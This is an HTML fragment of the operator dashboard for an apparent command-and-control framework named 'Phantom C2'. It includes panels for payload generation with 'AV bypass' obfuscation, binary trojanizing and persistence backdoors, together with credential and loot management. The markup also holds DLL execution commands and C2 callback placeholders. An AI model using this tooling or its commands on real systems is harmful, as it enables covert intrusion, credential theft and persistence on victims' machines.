      <div class="card" style="border-top:2px solid var(--violet)">
        <div class="card-header" style="display:flex;align-items:center;justify-content:space-between">
          <h3 style="margin:0;display:flex;align-items:center;gap:8px"><span>🔧</span> Payload Generator</h3>
          <span id="pl-selected-badge" style="font-size:11px;font-weight:700;padding:3px 10px;border-radius:10px;background:var(--violet-dim);color:var(--violet-light);border:1px solid rgba(124,58,237,0.3)">No type selected</span>
        </div>
        <div class="card-body padded">
          <div style="display:grid;grid-template-columns:1fr 340px;gap:20px">

            <!-- Left: Type selector + config -->
            <div>
              <!-- Category tabs -->
              <div style="display:flex;gap:4px;margin-bottom:14px;border-bottom:1px solid var(--border);padding-bottom:12px">
                <button onclick="plCategory('agent')" id="plcat-agent" class="pl-cat-btn pl-cat-active">⚡ Agent Binaries</button>
                <button onclick="plCategory('shell')" id="plcat-shell" class="pl-cat-btn">🌐 Web Shells</button>
                <button onclick="plCategory('stager')" id="plcat-stager" class="pl-cat-btn">💻 Stagers</button>
                <button onclick="plCategory('phishing')" id="plcat-phishing" class="pl-cat-btn">📧 Phishing</button>
                <button onclick="plCategory('mobile')" id="plcat-mobile" class="pl-cat-btn">📱 Mobile</button>
                <button onclick="plCategory('shellcode')" id="plcat-shellcode" class="pl-cat-btn">💉 Shellcode</button>
                <button onclick="plCategory('cimplant')" id="plcat-cimplant" class="pl-cat-btn">🛠️ C Implant</button>
              </div>

              <!-- Payload type cards -->
              <div id="pl-type-cards" style="display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin-bottom:16px"></div>

              <!-- Hidden select kept for JS compat -->
              <select id="pl-type" style="display:none" onchange="onPayloadTypeChange()">
                <option value="exe">exe</option><option value="exe-garble">exe-garble</option>
                <option value="dll">dll</option><option value="elf">elf</option>
                <option value="elf-garble">elf-garble</option><option value="darwin">darwin</option>
                <option value="aspx">aspx</option><option value="php">php</option>
                <option value="jsp">jsp</option><option value="powershell">powershell</option>
                <option value="bash">bash</option><option value="python">python</option>
                <option value="hta">hta</option><option value="vba">vba</option>
                <option value="shellcode">shellcode</option><option value="android">android</option>
                <option value="ios">ios</option><option value="app">app</option>
              </select>

              <!-- Listener -->
              <div style="margin-bottom:12px">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Listener (Callback)</label>
                <select id="pl-listener-select" onchange="onListenerSelect()" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;margin-bottom:6px">
                  <option value="">-- Select active listener --</option>
                </select>
                <input type="text" id="pl-url" placeholder="https://your-domain.com" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace;box-sizing:border-box">
              </div>

              <!-- Sleep + Jitter -->
              <div style="display:grid;grid-template-columns:1fr 1fr;gap:10px;margin-bottom:12px">
                <div>
                  <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Sleep (seconds)</label>
                  <input type="number" id="pl-sleep" value="10" min="1" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px">
                </div>
                <div>
                  <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Jitter (%)</label>
                  <input type="number" id="pl-jitter" value="20" min="0" max="50" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px">
                </div>
              </div>

              <!-- Kill Date + Working Time -->
              <div style="display:grid;grid-template-columns:1fr 1fr;gap:10px;margin-bottom:12px">
                <div>
                  <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Kill Date (optional)</label>
                  <input type="date" id="pl-killdate" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px">
                </div>
                <div>
                  <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Working Time (optional)</label>
                  <input type="text" id="pl-workingtime" placeholder="08:00-18:00" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;font-family:monospace">
                </div>
              </div>

              <!-- App template (hidden) -->
              <div id="pl-app-row" style="margin-bottom:12px;display:none">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">App Template</label>
                <select id="pl-app-template" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px">
                  <option value="">Loading templates...</option>
                </select>
              </div>

              <!-- Obfuscation -->
              <div style="margin-bottom:14px">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:8px">Obfuscation</label>
                <div style="display:grid;grid-template-columns:1fr 1fr 1fr;gap:6px">
                  <label id="obf-none" onclick="selectObf('none')" style="display:flex;flex-direction:column;align-items:center;gap:4px;padding:10px 6px;border:2px solid var(--violet);border-radius:8px;cursor:pointer;background:var(--violet-dim);text-align:center">
                    <span style="font-size:18px">🚫</span>
                    <span style="font-size:11px;font-weight:700;color:var(--violet-light)">None</span>
                    <span style="font-size:9px;color:var(--text-muted)">fastest build</span>
                    <input type="radio" name="pl-obfuscation" value="none" checked style="display:none">
                  </label>
                  <label id="obf-strip" onclick="selectObf('strip')" style="display:flex;flex-direction:column;align-items:center;gap:4px;padding:10px 6px;border:1px solid var(--border);border-radius:8px;cursor:pointer;background:var(--bg-input);text-align:center">
                    <span style="font-size:18px">✂️</span>
                    <span style="font-size:11px;font-weight:700;color:var(--text-muted)">Strip</span>
                    <span style="font-size:9px;color:var(--text-muted)">-s -w, ~60% size</span>
                    <input type="radio" name="pl-obfuscation" value="strip" style="display:none">
                  </label>
                  <label id="obf-garble" onclick="selectObf('garble')" style="display:flex;flex-direction:column;align-items:center;gap:4px;padding:10px 6px;border:1px solid var(--border);border-radius:8px;cursor:pointer;background:var(--bg-input);text-align:center">
                    <span style="font-size:18px">🛡️</span>
                    <span style="font-size:11px;font-weight:700;color:var(--text-muted)">Garble</span>
                    <span style="font-size:9px;color:var(--text-muted)">full AV bypass</span>
                    <input type="radio" name="pl-obfuscation" value="garble" style="display:none">
                  </label>
                </div>
              </div>

              <!-- DLL hint -->
              <div id="pl-dll-hint" style="display:none;margin-bottom:12px;padding:10px 14px;background:var(--cyan-dim);border:1px solid rgba(6,182,212,0.3);border-radius:8px;font-size:12px">
                <div style="color:var(--cyan);font-weight:700;margin-bottom:6px">📦 DLL Execution Methods</div>
                <div style="font-family:monospace;font-size:11px;line-height:2;color:var(--text-secondary)">
                  rundll32.exe phantom.dll,Start<br>
                  regsvr32 /s /i phantom.dll<br>
                  regsvr32 phantom.dll
                </div>
              </div>

              <!-- C implant hint -->
              <div id="pl-cimplant-hint" style="display:none;margin-bottom:12px;padding:10px 14px;background:var(--violet-dim);border:1px solid rgba(99,102,241,0.3);border-radius:8px;font-size:12px">
                <div style="color:var(--violet-light);font-weight:700;margin-bottom:6px">🛠️ C Implant Options</div>
                <div style="font-size:11px;line-height:1.8;color:var(--text-secondary)">
                  Callback URL accepts a comma-separated failover list (tries each in order):<br>
                  <span style="font-family:monospace">https://primary.example,https://backup.example</span>
                </div>
              </div>
            </div>

            <!-- Right: Output panel -->
            <div style="display:flex;flex-direction:column;gap:10px">
              <!-- Generate button -->
              <button onclick="generatePayload()" id="pl-btn" style="width:100%;padding:14px;font-size:14px;font-weight:700;background:linear-gradient(135deg,var(--violet),rgba(99,102,241,0.9));border:none;border-radius:var(--radius);color:#fff;cursor:pointer;letter-spacing:0.5px;transition:opacity .15s" onmouseover="this.style.opacity='.85'" onmouseout="this.style.opacity='1'">
                ⚡ &nbsp;Generate Payload
              </button>

              <!-- Output -->
              <div id="pl-output" style="flex:1;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius-lg);min-height:320px;overflow:hidden">
                <div style="display:flex;flex-direction:column;align-items:center;justify-content:center;height:320px;gap:10px;color:var(--text-muted)">
                  <div style="font-size:48px;opacity:0.15">⚡</div>
                  <div style="font-size:13px;font-weight:600">Select a payload type</div>
                  <div style="font-size:11px;opacity:.7">Output appears here after generation</div>
                </div>
              </div>
            </div>
          </div>
        </div>
      </div>

      <!-- Backdoor Generator -->
      <div style="display:grid;grid-template-columns:1fr 1fr;gap:14px;margin-top:14px">
        <div class="card" style="border-top:2px solid rgba(139,92,246,0.5);">
          <div class="card-header" style="border-bottom:1px solid var(--border);padding-bottom:12px;">
            <h3 style="margin:0;display:flex;align-items:center;gap:8px;"><span>💉</span> Binary Backdoor
              <span style="font-size:10px;font-weight:400;color:var(--text-muted);margin-left:auto;text-transform:uppercase;letter-spacing:1px;">Trojanizer</span>
            </h3>
            <p style="font-size:11px;color:var(--text-muted);margin:6px 0 0 0;">Original app runs normally · Agent calls back silently · Icon preserved</p>
          </div>
          <div class="card-body padded">

            <!-- Step 1: Target Binary -->
            <div style="margin-bottom:14px;">
              <div style="display:flex;align-items:center;gap:8px;margin-bottom:8px;">
                <span style="background:rgba(139,92,246,0.2);color:#a78bfa;border-radius:50%;width:20px;height:20px;display:flex;align-items:center;justify-content:center;font-size:11px;font-weight:700;flex-shrink:0;">1</span>
                <span style="font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;font-weight:600;">Select Target Binary</span>
              </div>
              <div style="display:flex;gap:6px;margin-bottom:6px;">
                <select id="bd-binary-select" onchange="onBinarySelect()" style="flex:1;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;">
                  <option value="">— Choose uploaded binary —</option>
                </select>
                <label style="display:inline-flex;align-items:center;gap:5px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);padding:0 12px;cursor:pointer;font-size:12px;color:var(--accent-light);white-space:nowrap;font-weight:600;" title="Upload binary to server">
                  ⬆ Upload
                  <input type="file" id="bd-upload-file" onchange="uploadBinary()" style="display:none;" accept=".exe,.elf,.bin,.so,.dll">
                </label>
              </div>
              <input type="text" id="bd-input" placeholder="or enter server path: /tmp/app.exe" style="width:100%;padding:7px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-muted);font-size:11px;font-family:monospace;box-sizing:border-box;">
            </div>

            <!-- Step 2: Listener -->
            <div style="margin-bottom:14px;">
              <div style="display:flex;align-items:center;gap:8px;margin-bottom:8px;">
                <span style="background:rgba(139,92,246,0.2);color:#a78bfa;border-radius:50%;width:20px;height:20px;display:flex;align-items:center;justify-content:center;font-size:11px;font-weight:700;flex-shrink:0;">2</span>
                <span style="font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;font-weight:600;">Callback Listener</span>
              </div>
              <select id="bd-listener" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;margin-bottom:6px;box-sizing:border-box;">
                <option value="">— Select listener —</option>
              </select>
              <input type="text" id="bd-url" placeholder="http://YOUR_C2_IP:8080" style="width:100%;padding:7px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace;box-sizing:border-box;">
            </div>

            <!-- Step 3: Options -->
            <div style="margin-bottom:14px;">
              <div style="display:flex;align-items:center;gap:8px;margin-bottom:8px;">
                <span style="background:rgba(139,92,246,0.2);color:#a78bfa;border-radius:50%;width:20px;height:20px;display:flex;align-items:center;justify-content:center;font-size:11px;font-weight:700;flex-shrink:0;">3</span>
                <span style="font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;font-weight:600;">Options</span>
              </div>
              <div style="display:grid;grid-template-columns:1fr 1fr;gap:8px;">
                <label style="display:flex;align-items:center;gap:6px;cursor:pointer;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);font-size:12px;color:var(--text-primary);">
                  <input type="radio" name="bd-obfuscate" value="none" checked style="accent-color:#a78bfa;"> None
                  <span style="color:var(--text-muted);font-size:10px;margin-left:auto;">standard</span>
                </label>
                <label style="display:flex;align-items:center;gap:6px;cursor:pointer;padding:9px 12px;background:rgba(139,92,246,0.08);border:1px solid rgba(139,92,246,0.3);border-radius:var(--radius);font-size:12px;color:var(--text-primary);">
                  <input type="radio" name="bd-obfuscate" value="garble" style="accent-color:#a78bfa;"> <span style="color:#a78bfa;font-weight:700;">Garble</span>
                  <span style="color:var(--text-muted);font-size:10px;margin-left:auto;">AV bypass</span>
                </label>
              </div>
            </div>

            <!-- Generate button -->
            <button onclick="backdoorBinary()" id="bd-btn" style="width:100%;padding:12px;font-size:14px;font-weight:700;background:linear-gradient(135deg,rgba(139,92,246,0.8),rgba(99,102,241,0.8));border:none;border-radius:var(--radius);color:#fff;cursor:pointer;transition:opacity .15s;letter-spacing:0.3px;" onmouseover="this.style.opacity='.85'" onmouseout="this.style.opacity='1'">
              💉 &nbsp;Backdoor Binary
            </button>

            <!-- Result area -->
            <div id="bd-result" style="margin-top:12px;font-size:13px;"></div>
          </div>
        </div>

        <div class="card">
          <div class="card-header" style="display:flex;align-items:center;justify-content:space-between">
            <h3 style="margin:0;display:flex;align-items:center;gap:8px"><span>🔓</span> Persistence Backdoors</h3>
            <span id="bd-os-badge" style="font-size:10px;font-weight:700;padding:3px 8px;border-radius:10px;background:rgba(99,102,241,0.15);color:var(--purple);border:1px solid rgba(99,102,241,0.3);letter-spacing:0.5px">WINDOWS</span>
          </div>
          <div class="card-body padded">
            <div style="margin-bottom:12px">
              <label style="display:block;font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px">Backdoor Type</label>
              <select id="bd-type" onchange="bdTypeChanged()" style="width:100%;padding:10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px">
                <optgroup label="── Windows ──" style="color:var(--text-muted)">
                  <option value="dll-sideload">DLL Sideloading</option>
                  <option value="lnk">LNK Shortcut Backdoor</option>
                  <option value="installer">Installer Wrapper (Trojanized Setup)</option>
                  <option value="service-dll">Windows Service DLL</option>
                  <option value="registry">Registry Run Key</option>
                  <option value="schtask">Scheduled Task (every 15min)</option>
                  <option value="wmi">WMI Event (fileless)</option>
                  <option value="office-template">Office Template Macro</option>
                  <option value="startup">Startup Folder VBScript</option>
                </optgroup>
                <optgroup label="── Linux ──" style="color:var(--text-muted)">
                  <option value="bashrc">Bash RC + Cron + Systemd</option>
                </optgroup>
              </select>
            </div>

            <div id="bd-opsec-bar" style="margin-bottom:12px;padding:7px 10px;border-radius:6px;font-size:11px;display:flex;align-items:center;gap:6px;background:rgba(234,179,8,0.08);border:1px solid rgba(234,179,8,0.25);color:#ca8a04"></div>

            <div id="bd-target-app-wrap" style="margin-bottom:12px">
              <label style="display:block;font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px">Target App</label>
              <input type="text" id="bd-target-app" placeholder="teams, chrome, slack, notepad..." style="width:100%;padding:10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px">
            </div>

            <div style="margin-bottom:14px">
              <label style="display:block;font-size:11px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:4px">Listener URL</label>
              <div style="display:flex;gap:6px">
                <select id="bd-persist-listener-sel" onchange="bdListenerSelChanged()" style="flex:1;padding:10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px">
                  <option value="">-- Select active listener --</option>
                </select>
              </div>
              <input type="text" id="bd-persist-url" placeholder="or type custom URL..." style="width:100%;margin-top:6px;padding:10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;font-family:monospace;box-sizing:border-box">
            </div>

            <button onclick="generatePersistBackdoor()" id="bd-persist-btn" style="width:100%;padding:12px;font-size:14px;font-weight:700;background:linear-gradient(135deg,rgba(99,102,241,0.8),rgba(139,92,246,0.8));border:none;border-radius:var(--radius);color:#fff;cursor:pointer;transition:opacity .15s;letter-spacing:0.3px" onmouseover="this.style.opacity='.85'" onmouseout="this.style.opacity='1'">
              🔓 &nbsp;Generate Backdoor
            </button>

            <div id="bd-persist-result" style="margin-top:12px"></div>
          </div>
        </div>
      </div>

      <!-- Payload History (like Mythic) -->
      <div class="card" style="margin-top:14px">
        <div class="card-header" style="display:flex;justify-content:space-between;align-items:center">
          <h3><span>📦</span> Payload History</h3>
          <button class="qbtn" onclick="loadPayloadHistory()" style="font-size:11px">Refresh</button>
        </div>
        <div class="card-body"><table>
          <thead><tr><th>ID</th><th>Type</th><th>Filename</th><th>Size</th><th>Listener</th><th>Created</th><th></th></tr></thead>
          <tbody id="payload-history-table"></tbody>
        </table></div>
      </div>
    </div>

    <!-- ══════ FILES / SCREENSHOTS / PROCESSES ══════ -->
    <div id="p-files" class="page">

      <!-- Agent selector -->
      <div style="display:flex;gap:12px;align-items:center;margin-bottom:16px;">
        <span style="color:var(--text-muted);font-size:12px;font-weight:600;text-transform:uppercase;letter-spacing:1px;">Target Agent</span>
        <div class="select-wrap">
          <select id="fb-agent" style="width:100%;padding:10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;min-width:220px;">
            <option value="">Select an agent...</option>
          </select>
        </div>
      </div>

      <!-- Three panels side by side -->
      <div style="display:grid;grid-template-columns:1fr 1fr 1fr;gap:14px;margin-bottom:16px;">

        <!-- File Browser -->
        <div class="card">
          <div class="card-header"><h3><span>📂</span> File Browser</h3></div>
          <div class="card-body padded">
            <div style="display:flex;gap:8px;margin-bottom:12px;">
              <input type="text" id="fb-path" placeholder="/ or C:\\" style="flex:1;padding:8px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;font-family:monospace;">
              <button class="btn" onclick="browseFiles()" style="padding:8px 14px;font-size:12px;">Browse</button>
            </div>
            <div style="display:flex;gap:6px;margin-bottom:10px;">
              <button class="qbtn" onclick="fbGoUp()" title="Go to parent directory">⬆ Up</button>
              <button class="qbtn" onclick="browseFiles()" title="Refresh current directory">🔄 Refresh</button>
            </div>
            <div id="fb-quick-btns" class="quick-actions" style="margin-bottom:10px;">
              <button class="qbtn" onclick="browseDir('/')">/ (root)</button>
              <button class="qbtn" onclick="browseDir('/home')">home</button>
              <button class="qbtn" onclick="browseDir('/etc')">etc</button>
              <button class="qbtn" onclick="browseDir('/tmp')">tmp</button>
            </div>
            <div id="fb-output" style="background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);padding:12px;min-height:200px;max-height:350px;overflow-y:auto;font-family:monospace;font-size:12px;color:var(--text-muted);white-space:pre-wrap;">
              Select an agent and path, then click Browse.
            </div>
          </div>
        </div>

        <!-- Screenshot -->
        <div class="card">
          <div class="card-header"><h3><span>📸</span> Screenshot</h3></div>
          <div class="card-body padded">
            <button class="btn" onclick="requestScreenshot()" style="width:100%;padding:10px;font-size:13px;margin-bottom:12px;">📸 Capture Screenshot</button>
            <div id="ss-output" style="background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);padding:12px;min-height:200px;display:flex;align-items:center;justify-content:center;">
              <div style="text-align:center;color:var(--text-muted);">
                <div style="font-size:40px;opacity:0.3;margin-bottom:8px;">📸</div>
                <p style="font-size:12px;">Click capture to request a screenshot from the agent.</p>
                <p style="font-size:11px;margin-top:4px;">Results appear in the agent's task history.</p>
              </div>
            </div>
          </div>
        </div>

        <!-- Process List -->
        <div class="card">
          <div class="card-header"><h3><span>⚙️</span> Process List</h3></div>
          <div class="card-body padded">
            <button class="btn" onclick="requestProcessList()" style="width:100%;padding:10px;font-size:13px;margin-bottom:12px;">⚙️ List Processes</button>
            <div id="ps-output" style="background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);padding:12px;min-height:200px;max-height:350px;overflow-y:auto;font-family:monospace;font-size:11px;color:var(--text-muted);white-space:pre-wrap;">
              Click to request the running process list from the agent.
            </div>
          </div>
        </div>
      </div>

      <!-- Agent Notes -->
      <div class="card">
        <div class="card-header"><h3><span>📝</span> Agent Notes</h3></div>
        <div class="card-body padded">
          <div style="display:flex;gap:8px;margin-bottom:12px;">
            <input type="text" id="note-input" placeholder="Add a note (creds, findings, pivot info...)" style="flex:1;padding:10px 14px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;" onkeydown="if(event.key==='Enter')addNote()">
            <button class="btn" onclick="addNote()" style="padding:10px 16px;">Add Note</button>
          </div>
          <div id="notes-list" style="max-height:200px;overflow-y:auto;">
            <div style="color:var(--text-muted);font-size:12px;padding:8px;">Select an agent to view notes.</div>
          </div>
        </div>
      </div>

      <!-- Search Output -->
      <div class="card">
        <div class="card-header"><h3><span>🔍</span> Search Task Output</h3></div>
        <div class="card-body padded">
          <div style="display:flex;gap:8px;margin-bottom:12px;">
            <input type="text" id="search-input" placeholder="Search across all agent output (passwords, hashes, configs...)" style="flex:1;padding:10px 14px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;" onkeydown="if(event.key==='Enter')searchOutput()">
            <button class="btn" onclick="searchOutput()" style="padding:10px 16px;">Search</button>
          </div>
          <div id="search-results" style="max-height:300px;overflow-y:auto;">
            <div style="color:var(--text-muted);font-size:12px;padding:8px;">Search results will appear here.</div>
          </div>
        </div>
      </div>
    </div>

    <!-- ══════ CREDENTIALS ══════ -->
    <div id="p-creds" class="page">
      <div class="card">
        <div class="card-header" style="display:flex;justify-content:space-between;align-items:center">
          <h3><span>🔑</span> Credential Manager</h3>
          <button class="qbtn" onclick="showAddCred()" style="font-size:11px">+ Add Credential</button>
        </div>
        <div class="card-body">
          <div id="add-cred-form" style="display:none;margin-bottom:16px;padding:14px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius)">
            <div style="display:grid;grid-template-columns:1fr 1fr 1fr 1fr auto;gap:8px;align-items:end">
              <div><label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;margin-bottom:3px">Source</label><input id="cred-source" placeholder="ds-gateway" style="width:100%;padding:6px 8px;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px"></div>
              <div><label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;margin-bottom:3px">Username</label><input id="cred-user" placeholder="admin" style="width:100%;padding:6px 8px;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px"></div>
              <div><label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;margin-bottom:3px">Password/Hash</label><input id="cred-pass" placeholder="P@ssword" style="width:100%;padding:6px 8px;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace"></div>
              <div><label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;margin-bottom:3px">Type</label><select id="cred-type" style="width:100%;padding:6px 8px;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px"><option>password</option><option>hash</option><option>token</option><option>key</option><option>cookie</option></select></div>
              <button class="qbtn" onclick="addCred()" style="padding:6px 14px;font-size:12px;background:var(--accent-glow);color:var(--accent-light)">Save</button>
            </div>
          </div>
          <table>
            <thead><tr><th>Source</th><th>Username</th><th>Password/Hash</th><th>Type</th><th>Added</th><th></th></tr></thead>
            <tbody id="cred-table"></tbody>
          </table>
        </div>
      </div>
    </div>

    <!-- ══════ LOOT ══════ -->
    <div id="p-loot" class="page">
      <div class="card">
        <div class="card-header"><h3><span>🎯</span> Loot Viewer</h3></div>
        <div class="card-body">
          <div style="display:flex;gap:8px;margin-bottom:14px">
            <select id="loot-filter" onchange="loadLoot()" style="padding:8px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px">
              <option value="all">All Types</option>
              <option value="credentials">Credentials</option>
              <option value="file">Files</option>
              <option value="screenshot">Screenshots</option>
              <option value="keylog">Keylogs</option>
              <option value="sysinfo">Sysinfo</option>
              <option value="output">Shell Output</option>
            </select>
            <button class="qbtn" onclick="loadLoot()" style="font-size:12px">Refresh</button>
          </div>
          <div id="loot-grid" style="display:grid;grid-template-columns:repeat(auto-fill,minmax(350px,1fr));gap:12px"></div>
        </div>
      </div>
    </div>

    <!-- ══════ PIVOT GRAPH ══════ -->
    <div id="p-pivotgraph" class="page">
      <div class="card">
        <div class="card-header" style="display:flex;justify-content:space-between;align-items:center">
          <h3><span>🗺️</span> Network Pivot Map</h3>
          <button class="qbtn" onclick="drawPivotGraph()" style="font-size:11px">Refresh</button>
        </div>
        <div class="card-body">
          <canvas id="pivot-canvas" width="900" height="500" style="width:100%;background:var(--bg-input);border-radius:var(--radius);border:1px solid var(--border)"></canvas>
          <div style="margin-top:10px;display:flex;gap:16px;justify-content:center;font-size:11px;color:var(--text-muted)">
            <span><span style="color:var(--green)">●</span> Active Agent</span>
            <span><span style="color:var(--red)">●</span> Dead Agent</span>
            <span><span style="color:var(--yellow)">●</span> Pivot Host</span>
            <span style="color:var(--accent-light)">─── SSH Pivot</span>
          </div>
        </div>
      </div>
    </div>

    <!-- ══════ IOC DASHBOARD ══════ -->
    <div id="p-ioc" class="page">
      <div class="card">
        <div class="card-header"><h3><span>🚨</span> Indicators of Compromise (IOC) Dashboard</h3></div>
        <div class="card-body">
          <div style="margin-bottom:14px;color:var(--text-muted);font-size:12px">Tracks artifacts generated during the engagement that defenders could detect.</div>
          <div style="display:grid;grid-template-columns:1fr 1fr;gap:14px" id="ioc-grid">
            <div class="card" style="margin:0">
              <div class="card-header"><h3 style="font-size:14px"><span>📂</span> Files Dropped</h3></div>
              <div class="card-body" id="ioc-files" style="font-family:monospace;font-size:11px;max-height:250px;overflow-y:auto"></div>
            </div>
            <div class="card" style="margin:0">
              <div class="card-header"><h3 style="font-size:14px"><span>🌐</span> Network Connections</h3></div>
              <div class="card-body" id="ioc-network" style="font-family:monospace;font-size:11px;max-height:250px;overflow-y:auto"></div>
            </div>
            <div class="card" style="margin:0">
              <div class="card-header"><h3 style="font-size:14px"><span>⚙️</span> Processes Created</h3></div>
              <div class="card-body" id="ioc-procs" style="font-family:monospace;font-size:11px;max-height:250px;overflow-y:auto"></div>
            </div>
            <div class="card" style="margin:0">
              <div class="card-header"><h3 style="font-size:14px"><span>🔧</span> Registry / Persistence</h3></div>
              <div class="card-body" id="ioc-persist" style="font-family:monospace;font-size:11px;max-height:250px;overflow-y:auto"></div>
            </div>
          </div>
        </div>
      </div>
      <div class="card" style="margin-top:14px">
        <div class="card-header" style="display:flex;justify-content:space-between;align-items:center">
          <h3><span>📜</span> Session Replay</h3>
          <select id="replay-agent" onchange="loadReplay()" style="padding:6px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px">
            <option value="">Select agent...</option>
          </select>
        </div>
        <div class="card-body">
          <div id="replay-output" style="background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);padding:14px;min-height:200px;max-height:400px;overflow-y:auto;font-family:monospace;font-size:11px;white-space:pre-wrap;color:var(--text-muted)">
            Select an agent to replay its session history.
          </div>
        </div>
      </div>
    </div>

    <!-- ══════ TEMPLATES ══════ -->
    <div id="p-templates" class="page">
      <div style="display:grid;grid-template-columns:1fr 1fr;gap:14px">
        <div class="card">
          <div class="card-header"><h3><span>📑</span> Command Templates</h3></div>
          <div class="card-body" id="template-list"></div>
        </div>
        <div class="card">
          <div class="card-header"><h3><span>🛡️</span> MITRE ATT&CK Mapping</h3></div>
          <div class="card-body">
            <div style="font-size:12px;color:var(--text-muted);margin-bottom:12px">Commands are mapped to MITRE ATT&CK techniques</div>
            <div id="mitre-map" style="display:grid;grid-template-columns:1fr 1fr;gap:6px"></div>
          </div>
        </div>
      </div>
      <div class="card" style="margin-top:14px">
        <div class="card-header"><h3><span>⚡</span> Auto-Tasks (Run on New Agent)</h3></div>
        <div class="card-body">
          <div style="display:flex;gap:8px;margin-bottom:12px">
            <select id="at-cmd" style="padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;width:150px">
              <option value="sysinfo">sysinfo</option>
              <option value="ifconfig">ifconfig</option>
              <option value="shell">shell</option>
              <option value="ps">ps</option>
              <option value="screenshot">screenshot</option>
            </select>
            <input id="at-args" placeholder="args (optional)" style="flex:1;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px">
            <button class="qbtn" onclick="addAutoTask()" style="padding:8px 14px;font-size:12px">+ Add</button>
          </div>
          <div id="autotask-list"></div>
        </div>
      </div>
    </div>

    <!-- ══════ AUDIT ══════ -->
    <div id="p-audit" class="page">
      <div class="card">
        <div class="card-header"><h3><span>📝</span> Operator Audit Log</h3></div>
        <div class="card-body"><table>
          <thead><tr><th>Time</th><th>Operator</th><th>Agent</th><th>Action</th><th>Detail</th></tr></thead>
          <tbody id="audit-table"></tbody>
        </table></div>
      </div>
    </div>

    <!-- ══════ DOCUMENTATION ══════ -->
    <div id="p-docs" class="page">
      <div class="card">
        <div class="card-header"><h3><span>📖</span> Phantom C2 Documentation</h3></div>
        <div class="card-body padded" style="font-size:13px;line-height:1.6;color:var(--text-primary)">
